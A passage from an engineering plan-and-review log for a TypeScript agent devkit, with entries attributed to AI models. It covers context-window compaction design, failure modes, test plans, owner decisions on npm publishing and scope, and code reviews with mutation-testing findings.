   fit is not sent, and the run throws `ContextWindowFullError("preflight")`,
   a clean error instead of the server's 400. A server refusal or a `length`
   stop at a full window throws `ContextWindowFullError` too.
4. **The devkit's context hooks** (new `kernel/src/devkit/context.ts`, pure
   apart from the provider calls). `planRequest` estimates the request with
   `HeuristicTokenCounter` and, when the estimate is `full`, re-checks once
   with `countTokensBounded` (tentacle's rule). `sizeRequest` clamps
   `maxTokens` to the room when the model's output cap is known. On
   Anthropic it always is (`anthropic.ts:169`). On OpenAI-compatible
   servers it is known only with `maxTokens`. It returns `full`.
   `isContextRefused` = `classifyStop({error}) === "server_refused_context"`.
   `isLengthContextFull` = tentacle's expression (`agent.ts:2354-2366`).
   `onContextFull` is a one-step ladder: compact once per run, then fail.
5. **The compaction** (`compact: "auto"`). The tail is chosen with
   `recentTailStart` (window/8), with `isSummary` = the devkit's own summary
   head. The head is summarised with `summarizeRolling` (bounded by the
   window and the model's output cap), using the devkit's NEUTRAL prompts.
   The decision made in this plan: tentacle's «coding-assistant» wording does
   not fit a general library. The text is in the module, and the owner can
   veto it at plan review. The new history is: the `system`-option message
   (index 0, by identity) + every other `role: "system"` message of the head
   in order (never summarised away, which differs from tentacle's
   `compactedHistory`) + ONE `user` message `"<head>\n\n<summary>"` + the
   verbatim tail. A `length` exit that leaves the history ending on an
   assistant message appends the loop's re-ask note (tentacle's
   `agent.ts:1720-1735`). The commit rewrites `messages` in place in ONE
   synchronous stretch (no `await` between `length = 0` and the push), then
   yields `{ type: "compaction", before, after, usage }` and returns `retry`.
   `before` is the estimate or the measured size that triggered it. `after`
   is the new history's estimate.
6. **Usage.** The summary calls cost tokens. They are added to `result.usage`
   (spend) and carried on the `compaction` event, and they are NOT emitted as
   `usage` events. FAQ 3 tells callers to read context fill from the last
   `usage` event, and a summary call's prompt is not the conversation's.
7. **`result.messages` after a compaction is the compacted conversation.**
   The caller persists it, and the next turn continues from it. Images in the
   summarised part are gone (named only: `renderMessage`), and so is the
   head's `reasoning`. Both are documented in the README.
8. **Failure → `ContextWindowFullError`.** This covers a second fill in the
   same run, a summary that is cut, empty or too big (`CompactError` from the
   summariser, its message carried as `cause`), and a window too small to
   compact (`planSummaryBudget`'s `TOO_SMALL`). The history is left untouched
   (nothing was committed). A cancel during the summary → `cancelled`, with
   the history untouched.
9. **`compact: "auto"` with no window known** (none declared, the probe found
   none) → `DevkitUsageError` at the first round, before anything is sent
   («compact: "auto" needs a context window: set contextWindow, or use a
   server that reports one»). An unbounded single summary call cannot fit a
   full window, so it is refused loudly and never attempted.

#### Files (dependency order)

S3c-1:
1. `kernel/src/context-budget.ts`, `kernel/src/token-counter.ts`,
   `kernel/src/compact.ts` (moved). `kernel/src/internal.ts` and
   `kernel/package.json` `exports` (the `./internal/…` subpaths).
2. `core/src/context-budget.ts`, `core/src/token-counter.ts`,
   `core/src/context.ts` → re-export shims (`core/src/attachments.ts`
   re-exports `IMAGE_TOKEN_ESTIMATE`).
3. `agent/src/compact.ts` (imports the moved summariser and passes its
   prompts and `isSummary`).
4. Moved unit tests follow their module
   (`git mv core/test/context-budget.test.ts` … into `kernel/test/`).
   Nothing else under `packages/{agent,core,daemon,cli}/test` changes.

S3c-2:
5. `kernel/src/providers/anthropic.ts` (`probeWindow` + `serverContextWindow`
   + the known-window table).
6. `kernel/src/devkit/types.ts` (`contextWindow`, `compact`, the event,
   `RunOptions`), `types.test-d.ts`, `kernel/src/devkit/errors.ts`
   (`ContextWindowFullError`; re-exported from `src/index.ts`).
7. `kernel/src/devkit/model.ts` (validate and carry `contextWindow`;
   `probeWindow: true` for Anthropic), `kernel/src/devkit/registry.ts` (the
   model's declared window next to its provider).
8. `kernel/src/devkit/context.ts` (new: the hooks, the ladder, the rebuild,
   the neutral prompts), `kernel/src/devkit/run.ts` (passes them; `usage`
   sum; the `compaction` event).
9. `kernel/api/devkit.api.d.ts` (snapshot), `kernel/README.md` («Long
   conversations»), `kernel/CHANGELOG.md`, the consumer typecheck
   (`kernel/consumer/typecheck.ts`).

#### Failure modes (and how each converges)

| Case | Converges to |
|---|---|
| The summariser's moved copy drifts from tentacle's (S3c-1) | Impossible by construction (one copy). The goldens + `agent/test/compact*.test.ts` unchanged prove it. |
| Tentacle's Anthropic sessions start probing | No: `probeWindow` is set only by `createAnthropic`. Test: a default `AnthropicProvider` has no `serverContextWindow`. |
| Probe slow, offline, 404 (a proxy `baseURL` with no `/models`) | Bounded and never rejects → the table → `undefined`. With `compact: "auto"` and no declared window → the `DevkitUsageError` of design 9; with a declared window, that one is used. |
| Estimate says full but it fits | One exact count (`countTokensBounded`) before refusing, as in tentacle. With no `countTokens`, the conservative estimate wins: compaction runs a little early, and nothing is lost. |
| Second fill in one run | `ContextWindowFullError`, carrying the first compaction's figures. Never a second summary (tentacle's one-ladder rule). |
| Summary cut, empty, or the window too small | `ContextWindowFullError` with the summariser's reason as `cause`, the history untouched. |
| Cancel or `break` during the summary | `stop: "cancelled"`, the history untouched (the commit is after every await). |
| `fromOption` slices a compacted history wrongly | The `system`-option message is kept at index 0 by identity. Test: `result.messages` never contains it. |
| A caller's own `role: "system"` messages | Kept verbatim at the head, never summarised away. |
| **Anthropic thinking blocks in the kept tail** (current Claude models check that replayed thinking blocks belong to the conversation that produced them, and a rewritten prefix can fail that check with a 400) | **Unverified: the first step of S3c-2's Execution is one live Anthropic call** (a compacted history whose tail carries a tool round's thinking block). If it 400s, the rebuild drops `reasoning` from the tail's assistant messages. That is a documented loss, and the tail is short. If the same check bites tentacle's own compaction, that is a separate `fix/` task, not S3c. |
| A summary call's usage is read as the context fill | It is not a `usage` event (design 6). |
| An OpenAI-compatible server with no output cap configured | No clamp (`maxOutputTokens` unknown), as in tentacle. `length` is then classified by measured usage only (`clamped: false`, `agent.ts:2358-2364`). |
| An existing S3 caller (no `compact`, no `contextWindow`) | Byte-identical requests (test, design 3). |

#### Tests (red first, on the assertion)

- **S3c-1:** the full gate, with the moved tests green in `kernel/test`;
  `git diff main -- packages/{agent,core,daemon,cli}/test` shows only the
  moves (renames); the goldens byte-identical. A kernel test runs
  `summarizeRolling` with custom `prompts` and asserts the request carries
  them. It is red before the parameter exists.
- **S3c-2** (`kernel/test/devkit-compact.test.ts`, fake `fetch` serving SSE,
  the `devkit-run.test.ts` pattern):
  1. Declared window 8k, a long history → the first request is NOT sent. A
     summary request is made, then the round is re-sent with `[system?,
     summary, tail]`. The events include `compaction` before `turn_end`, and
     `result.messages` starts with the summary. Red on S3 (the run sends the
     oversized request).
  2. A server 400 «context length exceeded» → a compaction and a retry.
     Without `compact`, `ContextWindowFullError("refused")`.
  3. A `length` stop at a full window → a compaction and the re-ask note.
  4. A second fill → `ContextWindowFullError`, with ONE summary request.
  5. An empty summary → `ContextWindowFullError`, the history unchanged.
  6. A cancel during the summary → `cancelled`, the history unchanged.
  7. No `compact` and no `contextWindow` → the request bodies equal S3's (a
     golden of the bodies).
  8. `contextWindow: 0`, `-1`, `1.5` or `NaN` → `DevkitUsageError` from the
     factory. `compact: "auto"` with no window → `DevkitUsageError` before
     any request.
  9. A lower declared window than the probed one wins. A higher one does not.
  10. Anthropic: the `/models/{id}` probe is read (`max_input_tokens`); a 404
      → the table; the tentacle-default provider never probes.
  11. The summary usage is in `result.usage` and not in a `usage` event.
  - Mutation: commit before the summary's await → test 6 red. Drop the
    `system` keep → the `fromOption` test red.
- The journey (`kernel/test/journey.test.ts`) gains one compaction leg per
  API. The consumer CI (Node/Bun/workerd) runs it on the packed tarball.

#### Merge gate

Full `bun run check` + `bun run protocol:bump` (no notes expected: S3c adds
nothing to the wire) + **harness bench vs `main`** for S3c-1 (it moves the
code tentacle compacts with) and again for S3c-2 (owner rule: core-loop
change). The private `harness-compare` is used, referenced by name only, and
it must include a task that crosses a compaction. The result goes into
Execution.

#### Owner questions (none blocks S3c-1)

1. Is the neutral devkit summary prompt acceptable instead of tentacle's
   «coding-assistant» one (design 5)?
2. Anthropic window: the live Models API first, the table only as a fallback
   (design 2). Is that OK?
3. Should `compact` later take options (for example a «keep-recent» share or
   a custom prompt)? Not in S3c: `"auto"` only.

#### S3c plan revision 1

*— claude-opus-5-5, 2026-12-28 (answers «## Plan review — S3c»; every finding accepted, none rebutted; checked at `7ba4cb1eb`)*

**Citation fixes:** `runAgent` passes only `runTools` at `kernel/src/devkit/run.ts:84`; the `fromOption` slice is `:120` (`:68` sets it).

**R1 (finding 1): the preflight is anchored on measured usage, and it counts the tools.**
- *Premise corrected.* Tentacle's estimate is `estimateUsed`
  (`agent/src/context-awareness.ts:148-162`, called at `agent.ts:2550`). With a
  valid anchor it is the provider's measured `promptTokens` of the last request
  plus a heuristic for the messages after it. With no anchor it is the whole
  history plus `JSON.stringify(tools)`. The anchor is set from the measured
  `done` (`anchorContext`, `agent.ts:2469-2477`, fed by the loop's
  `onUsage(usage, round, sent)`, `kernel/src/loop.ts:180`), and it is valid
  only while `history[len - 1]` is the same object. Design 4's «tentacle's
  rule» was wrong: a bare `HeuristicTokenCounter` under-counts code and ignores
  the tool schemas, so with a declared-lower window the run would silently go
  past it.
- *What moves:* `estimateUsed` does NOT move. It renders every message through
  `renderForModel` (`context-awareness.ts:62`), which adds tentacle's context
  lines and date stamps, and the devkit sends none of them. The devkit gets a
  kernel TWIN, `estimatePrompt(history, tools, anchor, counter)` in
  `kernel/src/devkit/context.ts`. It is the same algorithm over the messages
  exactly as the devkit sends them: the anchor by identity
  (`history[anchor.len - 1] === anchor.ref`), else everything plus
  `counter.countText(JSON.stringify(tools))`. The anchor comes from `onUsage`
  (only when `promptTokens > 0`, as in `anchorContext`) and is dropped at every
  compaction commit (as `agent.ts:1744` does).
- *Conservative where unanchored:* the devkit's counter uses `charsPerToken: 3`
  (the summariser's own planning ratio, `compact.ts:275`), not the default 4.
  A `full` estimate is still re-checked once with `countTokensBounded`, which
  is exact on Anthropic (`count_tokens`) and on servers with a tokenize
  endpoint (`openai.ts:382`).
- *New test 12 (red with the bare heuristic):* a declared window of 8k. Round
  1's fake reports a measured `usage.promptTokens` of 7 900 for a history the
  4-chars heuristic puts at about 5 000, and round 1 calls a tool. The test
  asserts that a summary request goes out BEFORE round 2's request. With the
  bare heuristic, round 2 is sent oversized (red).

**R2 (finding 2): exactly what moves next to the summariser.**
- (a) `CompactError` moves into `kernel/src/compact.ts`. `agent/src/compact.ts`
  **re-exports the kernel class** (`export { CompactError } from
  "@tentacle/kernel/internal/compact"`), so there is ONE class:
  `toBeInstanceOf(CompactError)` in `agent/test/compact.test.ts:96,117,141,153,194`
  and `compact-bounded.test.ts`, and every `instanceof` catch, hold unchanged.
- (b) `summarizeText` stays in `agent` (its only user is
  `cli/src/wiring.ts:1107`, a tentacle tool-output feature). The kernel exports
  the three helpers it shares, `collectSummary`, `cutReason` and `cutCause`,
  from `./internal/compact`, and `agent`'s `summarizeText` imports them. Its
  prompt (`SUMMARIZE_TEXT_SYSTEM`) stays in `agent`.
- (c) The user-facing texts become a parameter next to the prompts:
  `messages: { empty, cut(reason), noFit, tooSmall(window) }`. Tentacle passes
  today's strings verbatim («retry /compact» included, `compact.ts:58-67,142-144`).
  The devkit passes neutral ones («the summary was cut at the output limit»,
  etc.). `ContextWindowFullError`'s `cause` is the `CompactError` with the
  devkit's wording, and never TUI wording.

**R3 (finding 3): the usage sum, on the right functions.**
- *Premise corrected:* `collectSummary` already returns `usage`
  (`compact.ts:106-129`). It is dropped by `runSummaryChunk` (`:337-389`), by
  `splitChunk` (`:393-412`) and by the unbounded path (`:233`).
- *Change:* `runSummaryChunk` / `splitChunk` return `{ text, calls, usage }`,
  where `usage` is the sum of EVERY `collectSummary` outcome. That includes an
  attempt classified `context_full` from its usage (`:376-384`): it was sent
  and it was billed. An attempt refused by the pre-send estimate
  (`promptTokens > fitBound`, `:357-359`) sends nothing and adds nothing, even
  though `splitChunk` counts it in `calls` (`:409`). A server refusal thrown
  mid-stream reports no usage and adds nothing (honest: none was reported).
  `SummaryRun.usage` is additive, and tentacle ignores it.
- *Test 11 extended:* a bounded run that splits once after a measured
  `context_full`. Assert `compaction.usage` = the sum of the three sent calls'
  usage, the over-full attempt included.

**R4 (finding 4): a real byte-identity gate.**
- *Premise corrected:* there is no compaction golden. `agent/test/loop-golden.test.ts`
  covers loop rounds, not summariser requests.
- *New first step of S3c-1, on `main`, before any move:*
  `agent/test/compact-golden.test.ts`. It runs `Agent.prepareCompaction` with
  a bounded window small enough to plan ≥ 2 chunks, with a fake provider that
  answers the first chunk's call with a `length` stop at a full window, so the
  run splits once. It records every summariser request IN ORDER (`messages`,
  `maxTokens`, `tools`) and the returned history. The recording is committed as
  a fixture. *Non-vacuity:* mutate one character of `COMPACT_SYSTEM` → red;
  mutate `KEEP_RECENT_DIVISOR` → red. Both are recorded in Execution. The move
  must leave it green unchanged.
- *The overhead follows the prompts:* `planSummaryBudget` (`compact.ts:273-300`)
  counts the system prompt and the instruction in its overhead (`:279-285`).
  It reads them from the SAME `prompts` parameter, so the devkit plans its
  chunks against its own prompts. *Test:* a kernel test with a long custom
  system prompt gets a smaller `chunkTokens` than with the default (red if the
  overhead keeps reading the constant).
- *The bench must cross a compaction:* the private bench's task set is not in
  this repo, so no task can be cited by name. The gate is stated as a
  checkable condition instead. Each arm runs one task under a forced small
  window (tentacle's `contextBudget.window` set to 32k), and the report counts
  the `context_reset` events with `cause: "auto_compact"` per arm. The gate
  fails if either arm has none. The orchestrator names the task in Execution.
  The bench proves no regression in pass rate, rounds and tokens; byte-identity
  is proved by the golden above, not by the bench.

**R5 (finding 5): the probe opt-in, tested where it can fail.**
- `serverContextWindow` is assigned **per instance** in the
  `AnthropicProvider` constructor, only when `probeWindow: true`, and never
  declared on the prototype. *Test (provider level):* `new AnthropicProvider({…})`
  without the flag → `"serverContextWindow" in provider === false`.
- `RetryingModelProvider` always defines the method (`retry.ts:151`), so the
  wrapper cannot be the assertion point. *Test (tentacle level):* an `Agent`
  built on `RetryingModelProvider(new AnthropicProvider({…}))` makes no
  `/models` fetch, and its `serverWindow()` resolves `undefined`: through
  `contextUsage(...)`, `window.server` absent. Red if the method is moved to
  the prototype.
- *Table limits, stated:* the fallback table is keyed by exact Anthropic model
  ids. A dated alias, or a Bedrock/Vertex-style `baseURL` with prefixed ids
  (`anthropic.…`), misses it → `undefined` → design 9's error, unless
  `contextWindow` is declared. This is documented in the README.

**R6 (finding 6): design 9 is an asynchronous rejection.**
- The probe is async, so «`compact: "auto"` with no window known» is found at
  the first round's `planRequest`, after `runAgent` returned. `run.result`
  REJECTS with `DevkitUsageError`, and the iterator throws it. It is NOT the
  synchronous throw of `run.ts:44` (which stays for checks that need no I/O:
  `contextWindow` not a positive integer is still thrown by the factory). The
  summary/model requests sent before the rejection: **zero**; only the probe's
  GETs.
- *Test 8 split:* (8a) the factory throws synchronously on a bad
  `contextWindow`. (8b) `compact: "auto"`, a fake with no window anywhere →
  `run.result` rejects `DevkitUsageError`, and the fake saw no
  `/chat/completions` or `/messages` POST (only probe GETs).
- *Test 7 strengthened:* with neither option, the fake's fetch log equals
  S3's exactly: bodies AND the count and URLs of every fetch (no probe GET).
  Separately, with `contextWindow` set, the OpenAI probe's GETs (`/props`,
  `/models`, `/api/ps`, `openai.ts:282`) are expected and listed, and they are
  not a failure.

**R7 (finding 7, nits).**
- (a) The devkit's summary head is a marker no user writes naturally:
  `"[devkit: summary of the earlier conversation]"`. `isSummary` matches it
  only on a `user` message at the head position (after the leading `system`
  messages). A caller message that starts with it is misread only there, and
  the README says so.
- (b) The rebuild can leave two `user` messages in a row (summary + a tail
  that starts on `user`). Tentacle produces the same shape. Tests 1 and 3
  assert the request body for BOTH mappers (OpenAI: two `user` entries;
  Anthropic: the mapper's own same-role merging), and an Anthropic 400 on that
  shape would be red.
- (c) New test 4b: a summary that fits but leaves the retry still `full` →
  ONE summary request, then `ContextWindowFullError("preflight")`. The
  `compaction` event (with its `usage`) is yielded before the failure, and
  since `result` rejects, the run's usage so far is also carried on the error
  (`ContextWindowFullError.usage`).

**Files, as amended:** S3c-1 starts with `agent/test/compact-golden.test.ts`
(+ fixture) on `main`'s code. `kernel/src/compact.ts` also carries
`CompactError`, `collectSummary`, `cutReason`, `cutCause` and the `messages`
parameter. `agent/src/compact.ts` re-exports `CompactError` and keeps
`summarizeText`. S3c-2's `kernel/src/devkit/context.ts` adds `estimatePrompt`
and the anchor.

**Sizes unchanged:** S3c-1 `M · load-bearing`, S3c-2 `M · cross-module`.

## Execution — S0

*— claude-sonnet-5-5, 2026-12-26*

**Red first** (`bun test packages/providers/test/web-runtime.test.ts`, on today's `images.ts` + a bare `web.ts` re-export entry): 5 of 8 red on the assertion — no `node:`/`bun:` specifier (`images.ts → node:crypto`), no `Buffer`/`process` (`images.ts: Buffer`, `core/src/git.ts: process` ×2), `Bun.build` browser metafile holds `node:crypto|buffer|util|stream|events`, `crypto.subtle` missing → `name` undefined (no typed error), `base64.ts` absent. Then green.

**As built**
- `packages/providers/src/images.ts`: `createHash` → `sha256Hex` over `crypto.subtle.digest` (hex compare unchanged); `Buffer…base64` → `bytesToBase64`; new `ImageVerifyUnavailableError` thrown (before anything is sent) when `crypto.subtle` is missing; `selectToolImages` / `selectToolImageIds` / `selectRequestImages` take a trailing `frameTools` parameter, default `DESKTOP_FRAME_TOOL_NAMES` (no behaviour moves).
- New `src/base64.ts` (`bytesToBase64`, chunked, `Buffer`-identical), new `src/web.ts` (sse, tool-call-stream, both providers, images, retry), `package.json` `exports["./web"]`.
- New `test/web-runtime.test.ts` (9 tests): import-graph walk over providers + core + protocol; `Bun.build` browser; Web Crypto verify (good / mismatch skipped / missing → typed error); `bytesToBase64` vs `Buffer` for lengths 0–199 and 100 003; `frameTools` default vs `[]`.

**Non-vacuity by mutation** (each reverted): dropping `==` padding → base64 test red; `subtle` check disabled → typed-error test red; hash compare forced false → mismatch test red; `Buffer` back in `images.ts` → graph test red.

**Drift from plan**
- The plan said the core barrel is clean; `core/src/git.ts` uses `process` (`:223`, `:264`, inside spawn helpers, never called by the web path). The graph test skips that one file, with a comment. Not changed in S0 (out of scope); the bundle still builds for the browser with no `node:` input.
- `ImageVerifyUnavailableError` is exported from `images.ts` (so from the index and `web`); the test asserts by `.name`.

**Gate:** `bun run check` green — typecheck + lint (clean, 0/0) + 30599 pass, 0 fail, 29 skip (opt-in skips).

**Unverified:** the web entry has not been run in a real browser (only bundled + statically checked); `connect-timeout` & co. are simply not in `web.ts`.

## Review

### Owner verdict (2026-12-26)

*— claude-opus-5-5 (orchestrator), 2026-12-26, recording the owner's words*

- **Build now** («Continuiamo con devkit»), against the eval's «later» recommendation.
- **Scope, binding (owner):** OpenAI-compatible + Anthropic APIs, the core loop, vision, tool-call function definitions. Browser, desktop and every accessory feature stay OUT.
- **One loop:** tentacle itself consumes the kernel (option C), never a fork.
- **Public name (owner 2026-12-26): `@tentacle-so/devkit`.** The npm `@tentacle` scope is taken (an active npm user named «tentacle», packages modified 2026-11-08); `@tentacle-so` was free on 2026-12-26. The owner creates the npm account and the `@tentacle-so` org himself before S3.
- **npm (owner 2026-12-27):** the owner created his npm account and the `tentacle-so` org; the registry confirms the scope exists (no packages yet). Publishing at S3 goes through npm trusted publishing from GitHub Actions (no token), set up with the owner then.
- **Stability (owner 2026-12-27): `0.x`.** Breaking changes are allowed in minor versions while at `0.x`, always written in the release notes; the stability promise starts at `1.0`. (Decision 3 closed.)
- **Decision 4 (owner 2026-12-27, taken as recommended; reversible until the first publish): the hook API stays PRIVATE.** The public surface is only the façade: `runAgent`, `createOpenAICompatible`, `createAnthropic`, `defineTool`, `Message`/`ContentPart`, the events, `StopReason`, the errors. Tentacle uses a private `./internal` subpath that is NOT part of the semver promise; per «Implementation — S3» it is workspace-only and is not in the published package.
- **Publishing (owner 2026-12-27):** npm trusted publishing from GitHub Actions (OIDC, provenance, no long-lived token in CI). Agents never publish, never `npm login`, never read an npm token: each publish is a separate owner-approved step.
- **Still open, decided with the owner before the slice that needs it:** the first outside consumer (before S4; the eval's rule); Q1/Q2 of «Implementation — S3» (gate only the first publish).

## Plan review

*— claude-opus-5-5 (fresh context, same model as the planner: shared blind spots possible; a different model is advisable for S2a/S2b code review), 2026-12-26 — plan only, no gate run (no code yet)*

**VERDICT: REQUEST-CHANGES** — the shape (option C, one loop, S0 standalone) holds; the proofs that are supposed to protect S2a/S2b are partly vacuous, and S1's "tests unchanged" claim is false as written.

**Premises.** Checked every `agent.ts` line cited (≈140), `AgentConfig` = 37 fields (TRUE), C4 correction (TRUE: only `subagent.ts`), `export *` = 92 (TRUE), C11 additions (`images.ts:475/478`, `list-models.ts:108`, `connect-timeout.ts:124`, `decision-http.ts:13`: TRUE), `local-gate.ts:198-201` (TRUE), `tool.ts:257`, `registry.ts:62-64` (TRUE), constructors `wiring.ts:1862` / `subagent.ts:617` (TRUE), `integration.test.ts:475` (TRUE), providers read only role/content/toolCalls/toolCallId/attachments/reasoning (TRUE), only other `model.stream` is `compact.ts:113` (a summary call, not a loop: TRUE). No `AgentConfig` field forces a second loop.

**Findings**

1. **Steering-window mutation is vacuous.** `integration.test.ts:475` pins "no **macrotask**"; the planned mutation `await Promise.resolve()` after `drain()` is a microtask and leaves it green (and goldens too). Use `await new Promise((r) => setTimeout(r, 0))`. The planned kernel test "no microtask gap between `drain` and `turn_end`" is unsatisfiable: today `steerEvent` yields sit inside that window (`:2620-2623`, `:2843-2846`) — assert macrotask only.
2. **`betweenRounds` must be synchronous too.** `flushMidTurn` runs inside the no-await window (`:2618`); the plan types only `drain` as sync.
3. **Mapping is not complete.** Unmapped: `hooks.notifyModelRequest` (`:2318`, `:2778`) and `turnEndNotify` via `notifyTurnEnd` (`:3089`, 14 call sites); `await this.serverWindow()` (`:2184`, the round's one await before the drain; feeds prune/context/plan); the `privacy_notice` yield from `offerNotice` (`:2217-2223`) — `toolsForRound` returns defs, no event channel; `anchorContext(messages, sent, usage)` (`:2343`) needs `sent` from request build inside `observeRound`. None needs a second loop, but the table claims "all".
4. **Goldens miss side effects and determinism.** They record events/messages/requests, not hook side effects (`notifyModelRequest`, `turnEndNotify`, trace, `onTurnFinished`) — order drift there is invisible; add a recorded call log. `thinking.fact()` rides on messages and uses `performance.now()` unless `now` is injected — say the fixtures inject `now`. Missing scenarios: `agent_task` lane / parallel group, pre-flight `contextReset` gate (`:2256`), `session_start` hook, `privacy_notice`, `serverWindow`.
5. **S1 `git mv` breaks "every providers/core test unchanged".** 15 provider test imports are deep paths to moved modules (`../src/anthropic-provider.ts` ×6, `openai-provider.ts` ×3, `anthropic-cache.ts` ×2, `json-schema-2020.ts`, `server-facts.ts`, …) and 4 `core/test` files deep-import moved helpers. Plan shim re-export files at the old paths (and say so), or accept test edits and drop the claim.
6. **S1 default flip breaks an unchanged test.** Kernel `frameTools` default `[]` + providers re-export ⇒ `desktop-frame-budget.test.ts:50` (`selectToolImages(messages)` via `../src/index.ts`) loses desktop selection. The providers re-export must bind `DESKTOP_FRAME_TOOL_NAMES`.
7. **S2b single-broker mutation is vacuous.** Tentacle always passes `authorize`, so a kernel allow-all default is never reached. Mutate tentacle's binding (`allowAll` in place of `PermissionGate`) and/or the kernel ignoring the caller's `authorize`.
8. **Journey sequencing is inconsistent.** It goes "GREEN in S2a", but `runAgent` and the inline-bytes `AttachmentSource` (assertion (a)) are in S3's `public.ts`. Either add a minimal `runAgent` + inline source to S1/S2a's file list, or say GREEN in S3.
9. **S0 silent drop.** `crypto.subtle` missing ⇒ every image ref skipped like a hash mismatch: a silent loss of all images. Fail loud (typed error) instead. The graph test must also walk `@tentacle/protocol` (core imports it at runtime), not only core.
10. **Nits.** Counts: agent test files 111 (not 112), `test(` 1370, providers tests 36 (not 37), `new Agent(` in 271 test files. S0 leaves the desktop name in the "web" providers (C11's desktop half lands in S1) — state it. Scope: the executor's `laneOf`, `contextReset` interception and `resetBudget` outcome are accessory concepts — keep them in `./internal`, never the façade.

**Attacks tried:** a field forcing a second loop (none; `compact.ts` is one call); an await reopening the steering window (found 1, 2); hidden side-effect hooks (found 3, 4); test-unchanged claim vs `git mv` (found 5, 6); vacuous mutations (found 1, 7); S0 alone (holds: core barrel has no `node:`/`Buffer`; `protocol/src/json-schema.ts` `node:fs` is not exported by the barrel).

**Planner behaviour:** careful and source-faithful on `agent.ts`; weaker on test mechanics (mutations, import paths).

## Plan review — round 2

*— claude-opus-5-5 (fresh context, same model as the planner), 2026-12-26 — plan only, diff `f482e68cd..ccf264a89`*

**VERDICT: APPROVE** — F1–F10 are closed; three nits below must be applied when S1/S2a start (they are one-line plan fixes, no design change).

**Closure check (re-verified in source):**
F1 closed (macrotask mutation; kernel window test asserts macrotask only). F2 closed (`drain` + `betweenRounds` sync). F3 closed: `notifyTurnEnd` = 14 calls (`:2177`…`:2849`) + def `:3089`; `serverWindow` at `:2184` and `:2769` (TRUE); `onStop` before non-`end_turn` `turn_end` matches `:2675-2678`. F4 closed (call log, injected `now`, fixed window, the 5 scenarios). F5 closed: the 4 core deep imports are exactly `dsml`/`tool-call-leak`/`image-sniff`/`jpeg-decode`; `image-file.test.ts` goes via `../src/index.ts`. F6 closed; no deep-importing provider test exercises desktop frames (only `desktop-frame-budget.test.ts`, via `index.ts`). F7 closed (both mutations reach the real path). F8 closed (`run.ts` S1 stub → S2a internal `runAgent` + `inline-images.ts`). F9 closed (typed error; red-first is real: today's `node:crypto` path never throws; graph walks `protocol/src`). F10 closed.

**Nits (apply at execution start):**
1. **The new F2 mutation is vacuous — the F1 mistake again.** "Make `betweenRounds` async → red": an async function that resolves at once adds only a MICROTASK; `integration.test.ts:475` stays green. Use `betweenRounds` awaiting `setTimeout(0)`. (The sync type already fails `bun run typecheck` on a Promise return — say that this is the primary guard.)
2. **Shims vs wrappers disagree on the frame default.** Old-path shims (`providers/src/images.ts`, `openai-provider.ts`, `anthropic-provider.ts`) re-export the kernel's `[]` default, while `providers/src/index.ts` exports the bound wrappers. No test breaks today (checked), but one package then exposes two `selectToolImages` with different defaults. Have the three shims re-export the bound variants.
3. **Shim specifier needs an export.** `@tentacle/kernel/internal/<file>` requires an `"./internal/*"` subpath in `packages/kernel/package.json` (S1), not only S3's `./internal`. And `core/src/model.ts` must RE-EXPORT the moved types (`Usage`, `ModelStopReason`, `ChatRequest` base …), not only import them: 6 `core/test` files import types from `../src/model.ts`.

**Attacks tried:** a new hook opening the no-await window (`roundContext` is before `drain`; `onStop` sync — holds); deep imports beyond the shim list (none — holds); wrapper/shim default skew (nit 2); mutation non-vacuity of every new mutation (nit 1); S0 still standalone after F9 (holds: no dependency on S1).

**Planner behaviour:** accepted all findings, re-verified counts in source, no rebuttal padding; repeated the microtask slip once (nit 1).

## Review — S0

*— claude-opus-5-5, 2026-12-26 (fresh context; executor was claude-sonnet-5-5 — a different model, but the same family as the planner, so plan-level blind spots may survive)*

**VERDICT: REQUEST-CHANGES** — the code matches the plan and stays in scope (only `packages/providers` + this doc; no behaviour moves in tentacle), but the import-graph guard — the one S1 reuses — is partly vacuous.

**Findings**
1. **Graph walk misses multi-line imports** (`packages/providers/test/web-runtime.test.ts:27`, `[^"'\n;]*?` forbids newlines). Measured: the walk reaches 188 files, the browser bundle 190 — `providers/src/sampling-fields.ts` and `server-facts.ts` are never scanned; 47 multi-line value imports in walked files are never checked for `node:`/`bun:`. Mutation: `Buffer.from(...)` appended to `server-facts.ts` → **all 9 tests green** (the `Bun.build` test does not look for `Buffer`). A multi-line `import {…} from "node:crypto"` in `images.ts` is caught only by the bundle test. Fix: take the file set and specifiers from `Bun.Transpiler#scanImports` (or the `Bun.build` metafile inputs), and assert the walk equals the bundle's `packages/` inputs.
2. *Nit.* The identifier regex skips `globalThis.process` (lookbehind on `.`) and does not look for `Bun.`; a browser build succeeds with either. Add `Bun` and drop the `.` exclusion for `globalThis.`.
3. *Nit.* `frameTools` stops at `selectRequestImages` (`images.ts:262`); `buildImageOptions`/`resolveImages` do not take it (plan: "its callers"). No behaviour moves (default unchanged); S1 must plumb it.

**Gate** (`bun run check`, rerun): typecheck + lint clean, **30599 pass, 29 skip, 0 fail** (30628 tests, 2153 files).

**Red first** (verified): `main`'s `images.ts` under the new test → 5 red (specifier, identifier, bundle, typed error, frameTools).

**Mutations** (each reverted, tree clean): `frameTools` ignored → red; `subtle` missing returns `""` → red; base64 `=`→`==` → red; `process` in `sse.ts` → red; multi-line `node:` import → red (bundle test only); `Buffer` in `server-facts.ts` → **green** (F1).

**Premises:** `images.ts:20` `node:crypto` / `:478` `Buffer` TRUE; providers files in `web.ts` import none of `connect-timeout`/`select-provider`/`list-models`/`decision-http`/`local-gate` TRUE; core barrel clean FALSE (`core/src/git.ts` `process`, documented drift; tree-shaken out of the bundle — 0 `process` refs).

**Attacks tried:** behaviour skew in tentacle — `selectRequestImages` passes `MAX_DESKTOP_FRAMES` explicitly = the old default, `DESKTOP_FRAME_TOOL_NAMES` default unchanged, no caller passes a 4th/6th arg, `index.ts` and connect-timeout untouched (holds); `afterEach` deleting the real `subtle` (it is on the prototype — holds); browser claim — bundled `web.ts` loaded in Bun with `Buffer`/`process` removed, `resolveImages` verified + encoded an image via `crypto.subtle` (holds; a real browser/edge runtime remains unproven, as Execution says).

**Executor behaviour:** honest — drift and the unverified part stated, mutations real; missed that its own guard skips multi-line imports.

## Execution — S0 round 2

*— claude-sonnet-5-5, 2026-12-26 — answers «## Review — S0»*

